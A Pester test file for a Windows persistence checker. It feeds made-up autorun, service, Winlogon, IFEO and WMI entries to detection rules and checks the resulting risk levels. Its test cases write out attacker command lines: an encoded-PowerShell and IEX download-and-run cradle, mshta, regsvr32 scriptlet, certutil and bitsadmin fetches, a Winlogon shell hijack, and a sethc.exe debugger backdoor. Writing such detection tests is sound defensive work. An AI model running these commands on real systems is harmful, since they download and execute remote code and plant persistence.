# Pester 5 tests. They exercise only the decision logic with made-up entries, so they run on any
# computer and never read the real system.
#
#   Install-Module Pester -MinimumVersion 5.0 -Force -SkipPublisherCheck
#   Invoke-Pester -Path .\tests

BeforeAll {
    . "$PSScriptRoot\..\persistcheck.ps1"

    function New-TestItem {
        param(
            [string]$Source = 'RunKey',
            [string]$Name = 'Example',
            [string]$Command,
            $Exists = $true,
            $Signature = 'Valid',
            [string]$RunAs = ''
        )
        [pscustomobject]@{
            Source = $Source; Name = $Name; Location = 'test'; Command = $Command
            RunAs = $RunAs; Exists = $Exists; Signature = $Signature
        }
    }
    function Get-Level { param($Item) (Test-PersistItem -Item $Item).Level }
    function Get-Rules { param($Item) @((Test-PersistItem -Item $Item).Findings | ForEach-Object { $_.Rule }) }
}

Describe 'Get-CommandExecutable' {
    It 'reads <name>' -TestCases @(
        @{ name = 'a quoted path with spaces';    cmd = '"C:\Program Files\Foo\foo.exe" /bg';     want = 'C:\Program Files\Foo\foo.exe' },
        @{ name = 'an unquoted path with spaces'; cmd = 'C:\Program Files\Foo\foo.exe -k run';    want = 'C:\Program Files\Foo\foo.exe' },
        @{ name = 'a plain program name';         cmd = 'notepad.exe file.txt';                   want = 'notepad.exe' },
        @{ name = 'rundll32 with arguments';      cmd = 'rundll32.exe shell32.dll,Foo';           want = 'rundll32.exe' },
        @{ name = 'a bare word';                  cmd = 'something /x';                           want = 'something' }
    ) {
        Get-CommandExecutable $cmd | Should -Be $want
    }
    It 'returns nothing for empty input' {
        Get-CommandExecutable '' | Should -BeNullOrEmpty
        Get-CommandExecutable $null | Should -BeNullOrEmpty
    }
}

Describe 'Test-UserWritablePath' {
    It '<path> is user-writable: <want>' -TestCases @(
        @{ path = 'C:\Users\bob\AppData\Roaming\x\x.exe';          want = $true },
        @{ path = 'C:\Users\Public\x.exe';                         want = $true },
        @{ path = 'C:\Users\bob\Downloads\setup.exe';              want = $true },
        @{ path = 'C:\Windows\Temp\x.exe';                         want = $true },
        @{ path = 'C:\ProgramData\Foo\foo.exe';                    want = $true },
        @{ path = 'C:\ProgramData\Microsoft\Windows Defender\x.exe'; want = $false },
        @{ path = 'C:\Program Files\Foo\foo.exe';                  want = $false },
        @{ path = 'C:\Windows\System32\cmd.exe';                   want = $false },
        @{ path = '';                                              want = $false }
    ) {
        Test-UserWritablePath $path | Should -Be $want
    }
}

Describe 'a normal entry' {
    It 'is OK' {
        $i = New-TestItem -Command '"C:\Program Files\Foo\foo.exe" /bg'
        Get-Level $i | Should -Be 'OK'
        @(Get-Rules $i).Count | Should -Be 0
    }
    It 'carries the MITRE technique for its source' {
        (Test-PersistItem -Item (New-TestItem -Command 'C:\Windows\System32\cmd.exe')).Mitre | Should -Be 'T1547.001'
        (Test-PersistItem -Item (New-TestItem -Source 'ScheduledTask' -Command 'C:\Windows\System32\cmd.exe')).Mitre | Should -Be 'T1053.005'
        (Test-PersistItem -Item (New-TestItem -Source 'Service' -Command 'C:\Windows\System32\cmd.exe')).Mitre | Should -Be 'T1543.003'
    }
}

Describe 'P-01 user-writable location' {
    It 'a validly signed program in AppData is fine' {
        Get-Level (New-TestItem -Command 'C:\Users\bob\AppData\Local\Foo\foo.exe' -Signature 'Valid') | Should -Be 'OK'
    }
    It 'an unsigned program in AppData needs review' {
        Get-Level (New-TestItem -Command 'C:\Users\bob\AppData\Local\Foo\foo.exe' -Signature 'NotSigned') | Should -Be 'Review'
    }
    It 'an unchecked signature (null) needs review' {
        Get-Level (New-TestItem -Command 'C:\Users\bob\AppData\Local\Foo\foo.exe' -Signature $null) | Should -Be 'Review'
    }
    It 'a signature that no longer matches the file is suspicious' {
        Get-Level (New-TestItem -Command 'C:\Users\bob\AppData\Local\Foo\foo.exe' -Signature 'HashMismatch') | Should -Be 'Suspicious'
    }
    It 'unsigned and running as SYSTEM is suspicious (<who>)' -TestCases @(
        @{ who = 'SYSTEM' }, @{ who = 'NT AUTHORITY\SYSTEM' }, @{ who = 'LocalSystem' }, @{ who = 'S-1-5-18' }
    ) {
        Get-Level (New-TestItem -Source 'ScheduledTask' -Command 'C:\Users\Public\x.exe' -Signature 'NotSigned' -RunAs $who) | Should -Be 'Suspicious'
    }
    It 'unsigned and running as a normal user is only a review' {
        Get-Level (New-TestItem -Source 'ScheduledTask' -Command 'C:\Users\Public\x.exe' -Signature 'NotSigned' -RunAs 'bob') | Should -Be 'Review'
    }
}

Describe 'P-02 script hosts and download tools' {
    It 'flags <name> as suspicious' -TestCases @(
        @{ name = 'encoded PowerShell';   cmd = 'powershell.exe -NoP -enc SQBFAFgA' },
        @{ name = 'hidden PowerShell';    cmd = 'powershell -w hidden -File x.ps1' },
        @{ name = 'download and run';     cmd = 'powershell -c "IEX (New-Object Net.WebClient).DownloadString(''http://x/a'')"' },
        @{ name = 'mshta with a URL';     cmd = 'mshta.exe http://example.com/a.hta' },
        @{ name = 'regsvr32 scriptlet';   cmd = 'regsvr32 /s /n /u /i:http://x/a.sct scrobj.dll' },
        @{ name = 'rundll32 javascript';  cmd = 'rundll32.exe javascript:"\..\mshtml,RunHTMLApplication"' },
        @{ name = 'certutil download';    cmd = 'certutil -urlcache -f http://x/a.exe a.exe' },
        @{ name = 'bitsadmin transfer';   cmd = 'bitsadmin /transfer j http://x/a.exe C:\a.exe' }
    ) {
        Get-Level (New-TestItem -Command $cmd -Exists $true) | Should -Be 'Suspicious'
        Get-Rules (New-TestItem -Command $cmd -Exists $true) | Should -Contain 'P-02'
    }
    It 'does not flag an ordinary PowerShell script' {
        Get-Level (New-TestItem -Command 'powershell.exe -ExecutionPolicy Bypass -File C:\Scripts\backup.ps1') | Should -Be 'OK'
    }
    It '-ExecutionPolicy is not mistaken for the -e option' {
        Get-Rules (New-TestItem -Command 'powershell -ExecutionPolicy Bypass -File a.ps1') | Should -Not -Contain 'P-02'
    }
    It 'plain mshta, wscript and cscript need review' -TestCases @(
        @{ cmd = 'C:\Windows\System32\mshta.exe C:\apps\x.hta' },
        @{ cmd = 'wscript.exe C:\Scripts\login.vbs' },
        @{ cmd = 'cscript.exe C:\Scripts\login.vbs' }
    ) {
        Get-Level (New-TestItem -Command $cmd) | Should -Be 'Review'
    }
}

Describe 'P-03 and P-04' {
    It 'a web address in the command needs review' {
        Get-Rules (New-TestItem -Command '"C:\Program Files\Foo\foo.exe" --update-url https://example.com') | Should -Contain 'P-03'
    }
    It 'a missing program file needs review' {
        $i = New-TestItem -Command '"C:\Program Files\Gone\gone.exe"' -Exists $false
        Get-Level $i | Should -Be 'Review'
        Get-Rules $i | Should -Contain 'P-04'
    }
    It 'an unknown existence (null) is not treated as missing' {
        Get-Rules (New-TestItem -Command '"C:\Program Files\Foo\foo.exe"' -Exists $null) | Should -Not -Contain 'P-04'
    }
}

Describe 'P-05 unquoted service path' {
    It 'flags a service path with spaces and no quotes' {
        Get-Rules (New-TestItem -Source 'Service' -Command 'C:\Program Files\Foo\foo.exe -k run') | Should -Contain 'P-05'
    }
    It 'does not flag it when quoted' {
        Get-Rules (New-TestItem -Source 'Service' -Command '"C:\Program Files\Foo\foo.exe" -k run') | Should -Not -Contain 'P-05'
    }
    It 'does not flag a path without spaces' {
        Get-Rules (New-TestItem -Source 'Service' -Command 'C:\Windows\system32\svchost.exe -k netsvcs') | Should -Not -Contain 'P-05'
    }
    It 'only applies to services' {
        Get-Rules (New-TestItem -Source 'RunKey' -Command 'C:\Program Files\Foo\foo.exe -k run') | Should -Not -Contain 'P-05'
    }
}

Describe 'P-10 Winlogon' {
    It 'the default Shell is fine'      { Get-Level (New-TestItem -Source 'Winlogon' -Name 'Shell' -Command 'explorer.exe') | Should -Be 'OK' }
    It 'a changed Shell is suspicious'  { Get-Level (New-TestItem -Source 'Winlogon' -Name 'Shell' -Command 'explorer.exe, evil.exe') | Should -Be 'Suspicious' }
    It 'the default Userinit is fine'   { Get-Level (New-TestItem -Source 'Winlogon' -Name 'Userinit' -Command 'C:\Windows\system32\userinit.exe,') | Should -Be 'OK' }
    It 'an extra Userinit program is suspicious' {
        Get-Level (New-TestItem -Source 'Winlogon' -Name 'Userinit' -Command 'C:\Windows\system32\userinit.exe,C:\x\evil.exe') | Should -Be 'Suspicious'
    }
}

Describe 'P-11 Image File Execution Options' {
    It 'a debugger on a program is suspicious' {
        Get-Level (New-TestItem -Source 'IFEO' -Name 'sethc.exe' -Command 'C:\Windows\System32\cmd.exe') | Should -Be 'Suspicious'
    }
    It 'the Visual Studio JIT debugger is only a review' {
        Get-Level (New-TestItem -Source 'IFEO' -Name 'app.exe' -Command '"C:\Windows\system32\vsjitdebugger.exe" -p %ld') | Should -Be 'Review'
    }
}

Describe 'P-12 WMI event consumers' {
    It 'is suspicious by itself' {
        $i = New-TestItem -Source 'WmiConsumer' -Command 'C:\Program Files\Foo\foo.exe' -Exists $true
        Get-Level $i | Should -Be 'Suspicious'
        Get-Rules $i | Should -Contain 'P-12'
    }
}

Describe 'result shape' {
    It 'keeps every finding with its rule and reason' {
        $r = Test-PersistItem -Item (New-TestItem -Command 'powershell -enc AAAA' -Exists $false)
        $r.Level | Should -Be 'Suspicious'
        @($r.Findings).Count | Should -BeGreaterOrEqual 2
        foreach ($f in $r.Findings) { $f.Reason | Should -Not -BeNullOrEmpty }
    }
    It 'the worst finding sets the level' {
        $r = Test-PersistItem -Item (New-TestItem -Command 'powershell -enc AAAA' -Exists $false)
        $r.Level | Should -Be 'Suspicious'
    }
}

Describe 'text report' {
    It 'hides OK entries unless asked, and counts the rest' {
        $results = @(
            (Test-PersistItem -Item (New-TestItem -Name 'good' -Command '"C:\Program Files\Foo\foo.exe"')),
            (Test-PersistItem -Item (New-TestItem -Name 'odd' -Command 'wscript.exe C:\x.vbs')),
            (Test-PersistItem -Item (New-TestItem -Name 'bad' -Command 'powershell -enc AAAA'))
        )
        $text = (Format-PersistText -Results $results -TotalScanned 3 -IsAdmin $true -ShowAll $false) -join "`n"
        $text | Should -Match '3 entries checked: 1 suspicious, 1 to review'
        $text | Should -Match 'bad'
        $text | Should -Match 'odd'
        $text | Should -Not -Match 'good'
        $all = (Format-PersistText -Results $results -TotalScanned 3 -IsAdmin $true -ShowAll $true) -join "`n"
        $all | Should -Match 'good'
    }
    It 'lists suspicious entries before review entries' {
        $results = @(
            (Test-PersistItem -Item (New-TestItem -Name 'odd' -Command 'wscript.exe C:\x.vbs')),
            (Test-PersistItem -Item (New-TestItem -Name 'bad' -Command 'powershell -enc AAAA'))
        )
        $text = (Format-PersistText -Results $results -TotalScanned 2 -IsAdmin $true -ShowAll $false) -join "`n"
        $text.IndexOf('bad') | Should -BeLessThan $text.IndexOf('odd')
    }
    It 'warns when not running as administrator' {
        $text = (Format-PersistText -Results @() -TotalScanned 0 -IsAdmin $false -ShowAll $false) -join "`n"
        $text | Should -Match 'not running as administrator'
    }
    It 'says nothing stood out when clean' {
        $text = (Format-PersistText -Results @() -TotalScanned 0 -IsAdmin $true -ShowAll $false) -join "`n"
        $text | Should -Match 'Nothing stood out'
    }
}
